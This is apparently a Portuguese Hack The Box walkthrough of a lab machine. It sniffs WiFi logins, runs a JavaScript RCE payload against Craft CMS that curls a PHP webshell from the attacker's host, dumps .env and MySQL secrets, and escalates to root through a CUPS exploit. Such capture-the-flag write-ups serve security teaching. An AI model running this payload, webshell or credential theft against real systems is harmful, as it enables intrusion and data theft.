### 1. Reconhecimento (Nmap)

Primeiro, vamos descobrir todas as portas e serviços em execução no alvo:

```
attacker@machine:~$ sudo nmap -sS -Pn --min-rate 5000 -p- <IP>

PORT     STATE SERVICE
22/tcp   open  ssh
3389/tcp open  ms-wbt-server
```

O serviço `ms-wbt-server` é o nome oficialmente registrado pela IANA para a porta 3389 (TCP/UDP), que corresponde ao **Microsoft Windows-based Terminal Server** — ou seja, o serviço de RDP (Remote Desktop Protocol) do Windows.

### 2. Acesso Inicial via RDP

Como o Hack The Box forneceu credenciais, vamos utilizá-las para nos conectarmos via RDP:

```
attacker@machine:~$ rdesktop -u contractor -p 'Contractor2026!' <IP>
```

Já dentro da máquina via RDP e autenticado, verificamos se o usuário `contractor` possui permissões para executar comandos como `root`:

```
contractor@airside-ws01:~$ sudo -l

User contractor may run the following commands on airside-ws01:
	(ALL : ALL) ALL

contractor@airside-ws01:~$ sudo su # Virar root

root@airside-ws01:/home/contractor#
```
### 3. Descoberta da Rede WiFi

Ao abrir o navegador Chromium, o sistema redireciona automaticamente para uma página que menciona uma rede sem fio chamada "HTB International WiFi". Vamos então listar as interfaces de rede sem fio disponíveis na máquina:

```
root@airside-ws01:~# iw dev

phy#2: wlan2 (managed)
phy#3: wlan3 (managed)
```

Existem duas interfaces wireless disponíveis. Vamos exibir os pontos de acesso próximos e seus detalhes:

```
root@airside-ws01:~# nmcli device wifi list

IN-USE  BSSID              SSID                    MODE   CHAN  RATE
        02:00:00:00:00:00  HTB International WiFi  Infra  6     0 Mbit/s  100
```

Confirmamos que a rede "HTB International WiFi" realmente existe. Vamos ativar a interface `wlan2` e conectar a ela:

```
root@airside-ws01:~# ip link set wlan2 up
root@airside-ws01:~# iw dev wlan2 connect "HTB International WiFi"
root@airside-ws01:~# sleep 5
root@airside-ws01:~# iw dev wlan2 link

Connected to 02:00:00:00:00:00 (on wlan2)
```

### 4. Interceptação de Tráfego (Wireless Sniffing)

Com a conexão estabelecida via `wlan2`, vamos colocar a interface `wlan3` em modo monitor para capturar todos os quadros (frames) trafegando no canal 6 (canal da rede "HTB International WiFi"):

```
root@airside-ws01:~# ip link set wlan3 down
root@airside-ws01:~# iw dev wlan3 set type monitor
root@airside-ws01:~# ip link set wlan3 up
root@airside-ws01:~# iw dev wlan3 set channel 6
```

Com `wlan3` em modo monitor, usamos o Tshark com filtros específicos para capturar apenas requisições HTTP do tipo POST:

```
root@airside-ws01:~# tshark -i wlan3 -Y "http.request.method == POST" -T fields -e ip.src -e http.request.uri -e http.file_data

10.13.37.132	/miles/login.php	757365726e616d653d6a656e6e792670617373776f72643d466c316768744465636b3230323621
```

O payload capturado está em hexadecimal, direcionado a `/miles/login.php`. Vamos convertê-lo para texto simples:

```
root@airside-ws01:~# echo "757365726e616d653d6a656e6e792670617373776f72643d466c316768744465636b3230323621" | xxd -r -p; echo 

username=jenny&password=Fl1ghtDeck2026!
```

### 5. Acesso à Aplicação Web (Craft CMS)

Com as novas credenciais e sabendo que a máquina resolve o domínio `portal.international.htb`, vamos obter o IP correspondente:

```
root@airside-ws01:~# getent hosts portal.international.htb

10.13.37.10     portal.international.htb
```

Ao testar algumas URLs manualmente na aplicação, encontramos um formulário de login em `/admin`. Usando as credenciais obtidas via interceptação de tráfego, conseguimos acesso ao dashboard. No rodapé da página é possível ler que a aplicação roda **Craft CMS 5.9.8**, versão vulnerável à falha catalogada como **CVE-2026-33157**.

### 6. Exploração do CVE-2026-33157 (RCE)

A vulnerabilidade consiste na injeção das palavras-chave `as` e `on` dentro do parâmetro `fieldLayouts` de uma requisição processada pelo mecanismo de _behavior/event_ do Yii2. Esse parâmetro é processado sem o devido saneamento, permitindo execução remota de código (RCE).

Antes de explorar a falha, criamos uma webshell PHP simples e subimos um servidor HTTP local para hospedá-la:

```
contractor@airside-ws01:$ echo '<?php system($_GET["cmd"]); ?>' > shell.php

contractor@airside-ws01:$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (<http://0.0.0.0:8000/>) ...
```

Com a webshell e o servidor prontos, executamos o seguinte payload no console do DevTools do navegador:

js

```js
(async () => {
  const csrf = window.Craft.csrfTokenValue;
  const fire = (cmd) => {
    const b = { elementType: "craft\\elements\\Category", siteId: 1, search: "",
      condition: { class: "craft\\elements\\conditions\\ElementCondition",
        elementType: "craft\\elements\\Category",
        fieldLayouts: [ { "as rce": {
          "__class": "yii\\behaviors\\AttributeTypecastBehavior",
          "__construct()": [ {
            attributeTypes: {
              typecastBeforeSave: ["Psy\\Readline\\Hoa\\ConsoleProcessus","execute"]
            },
            typecastBeforeSave: cmd
          } ] }, "on *": "self::beforeSave" } ] } };
    const url='/index.php?p=admin/actions/element-search/search';
    return fetch(url,{method:'POST',headers:{
      'Content-Type':'application/json',
      'Accept':'application/json',
      'X-CSRF-Token':csrf
    },body:JSON.stringify(b)});
  };
  await fire("curl http://<WLAN2_IP>:8000/shell.php --output /var/www/portal/web/index.php");
})()
```

Em resumo, esse payload explora uma desserialização insegura, transformando uma falha de validação de dados em execução arbitrária de comandos — resultando na substituição da página inicial do site pelo backdoor PHP.

### 7. Enumeração Pós-Exploração (.env e MySQL)

Com a webshell ativa, navegamos pelo sistema de arquivos até localizar um arquivo `.env` sensível:

```
contractor@airside-ws01:$ curl "http://portal.international.htb/index.php?cmd=cat+/var/www/portal/.env"

...
CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr
...
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftDB_pw_2026
CRAFT_DB_TABLE_PREFIX=
...
```

Com as credenciais do banco MySQL em mãos, enumeramos o banco de dados:

```
http://portal.international.htb/index.php?cmd=mysql -u craftuser -pCraftDB_pw_2026 -e 'SHOW DATABASES;'
... craft ...

http://portal.international.htb/index.php?cmd=mysql -u craftuser -pCraftDB_pw_2026 craft -e 'SHOW TABLES;'
... htbairways_settings ...

http://portal.international.htb/index.php?cmd=mysql -u craftuser -pCraftDB_pw_2026 craft -e 'SELECT * FROM htbairways_settings;'
id  name                value
1   mailRelayPassword   u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=
2   mailRelayHost       mail.htbairways.htb
3   mailRelayPort       587
4   mailRelayUser       aporter
```

### 8. Decriptografia de Credenciais (Yii Security)

A tabela `htbairways_settings` contém uma senha criptografada para o usuário `aporter`. Podemos decriptá-la usando a própria classe `yii\base\Security::decryptByKey()`, que utiliza AES-256-CBC combinado com HMAC. Criamos um script PHP para isso e o codificamos em base64 (facilitando sua execução remota via webshell):

```
contractor@airside-ws01:~$ cat > decrypt.php << 'EOF'
<?php
require "/var/www/portal/vendor/autoload.php";
$s = new yii\base\Security();
$key = "IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr";
$blob = "u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=";
echo $s->decryptByKey(base64_decode($blob), $key), "\n";
EOF

contractor@airside-ws01:~$ base64 -w0 decrypt.php

P3BocApyZXF1aXJlICIvdmFyL3d3dy9wb3J0YWwvdmVuZG9yL2F1dG9sb2FkLnBocCI7CiRzID0gbmV3IHlpaVxiYXNlXFNlY3VyaXR5KCk7CiRrZXkgPSAiSUdja2loaUZLNjRfbHJTZ0pKNlFMa2lQei1vdzEzTHIiOwokYmxvYiA9ICJ1MEU3T2diQmVXaGhQbjFIYWpzRk1EZzBaREpoTnpVd1pUVXlOR014WWpCbFpEazBNR0ZrWldFNU1tRXlNemMwWmpobU1tTTRPR05pTlRSaU5EQXpaVEEyWVdGak0yVTVPV1UyWVdJek1HVVByR05tSXdxVU9QTDNZMGdhaHhSRjV3dndzQkhkQTNQZjQrZDFYblE0STNXL2NxREY3UHIvNThxVmZQb05sNXc9IjsKZWNobyAkcy0+ZGVjcnlwdEJ5S2V5KGJhc2U2NF9kZWNvZGUoJGJsb2IpLCAka2V5KSwgIlxuIjsK
```

Agora basta decodificar e executar o script via webshell:

```
http://portal.international.htb/index.php?cmd=echo%20PD9waHAKcmVxdWlyZSAiL3Zhci93d3cvcG9ydGFsL3ZlbmRvci9hdXRvbG9hZC5waHAiOwokcyA9IG5ldyB5aWlcYmFzZVxTZWN1cml0eSgpOwoka2V5ID0gIklHY2tpaGlGSzY0X2xyU2dKSjZRTGtpUHotb3cxM0xyIjsKJGJsb2IgPSAidTBFN09nYkJlV2hoUG4xSGFqc0ZNRGcwWkRKaE56VXdaVFV5TkdNeFlqQmxaRGswTUdGa1pXRTVNbUV5TXpjMFpqaG1NbU00T0dOaU5UUmlOREF6WlRBMllXRmpNMlU1T1dVMllXSXpNR1VQckdObUl3cVVPUEwzWTBnYWh4UkY1d3Z3c0JIZEEzUGY0K2QxWG5RNEkzVy9jcURGN1ByLzU4cVZmUG9ObDV3PSI7CmVjaG8gJHMtPmRlY3J5cHRCeUtleShiYXNlNjRfZGVjb2RlKCRibG9iKSwgJGtleSksICJcbiI7Cg==%20|%20base64%20-d%20|%20php

Skyp0rt_Relay!26
```

### 9. Acesso SSH como `aporter`

Com a senha decriptada, conseguimos acesso SSH ao servidor:

```
contractor@airside-ws01:~$ ssh aporter@10.13.37.10

...
password: Skyp0rt_Relay!26
```

### 10. Escalonamento de Privilégios via CVE-2026-34990 (CUPS)

Já autenticado com um usuário mais privilegiado, enumeramos as portas locais abertas:

```
aporter@portal:~$ ss -tlnp

State      Recv-Q     Send-Q         Local Address:Port           Peer Address:P
...
LISTEN     0          4096               127.0.0.1:631                 0.0.0.0:*
...
```

A porta 631 corresponde ao **CUPS** (_Common Unix Printing System_), o sistema de gerenciamento de impressão usado no Linux e no macOS. Verificamos a versão instalada:

```
aporter@portal:~$ cups-config --version

2.4.16
```

Essa versão do CUPS é vulnerável à falha **CVE-2026-34990**. O ataque consiste em:

1. abrir um servidor IPP falso na mesma máquina do CUPS;
2. fazer com que o serviço CUPS se autentique de volta nesse servidor IPP, vazando um token de autorização local;
3. combinar esse token com as permissões `CUPS-Create-Local-Printer` e `printer-is-shared=true` para manipular arquivos com permissões de root;
4. usar esse acesso para adicionar `ALL` ao arquivo `sudoers`, concedendo ao usuário atual permissão para executar qualquer ação como root.

Utilizamos um [exploit público](https://github.com/bara-almustafa/CVE-2026-34990-poc) que automatiza todo o processo:

```
aporter@portal:~$ ./exploit.py -c 'cat /root/root.txt'

 ██████╗ ██╗  ██╗ ██████╗██╗   ██╗██████╗ ███████╗██████╗ ███████╗ ██████╗ ██╗     ██████╗ ██╗███████╗██████╗
██╔═████╗╚██╗██╔╝██╔════╝╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗██╔════╝██╔═══██╗██║     ██╔══██╗██║██╔════╝██╔══██╗
██║██╔██║ ╚███╔╝ ██║      ╚████╔╝ ██████╔╝███████╗██████╔╝█████╗  ██║   ██║██║     ██║  ██║██║█████╗  ██████╔╝
████╔╝██║ ██╔██╗ ██║       ╚██╔╝  ██╔══██╗╚════██║██╔══██╗██╔══╝  ██║   ██║██║     ██║  ██║██║██╔══╝  ██╔══██╗
╚██████╔╝██╔╝ ██╗╚██████╗   ██║   ██████╔╝███████║██║  ██║███████╗╚██████╔╝███████╗██████╔╝██║███████╗██║  ██║
 ╚═════╝ ╚═╝  ╚═╝ ╚═════╝   ╚═╝   ╚═════╝ ╚══════╝╚═╝  ╚═╝╚══════╝ ╚═════╝ ╚══════╝╚═════╝ ╚═╝╚══════╝╚═╝  ╚═╝
  CVE-2026-34990 :: CUPS <= 2.4.16 Local Privilege Escalation
  automation by 0xcybersoldier

[*] Triggering CUPS token leak as aporter...
[+] Captured CUPS Local authorization token
[*] File-write race: attempt 1/8, queue cve34990f36875891
[+] Root access confirmed; starting requested action
17bcd0f817fa3ab70b3332ad00077041
```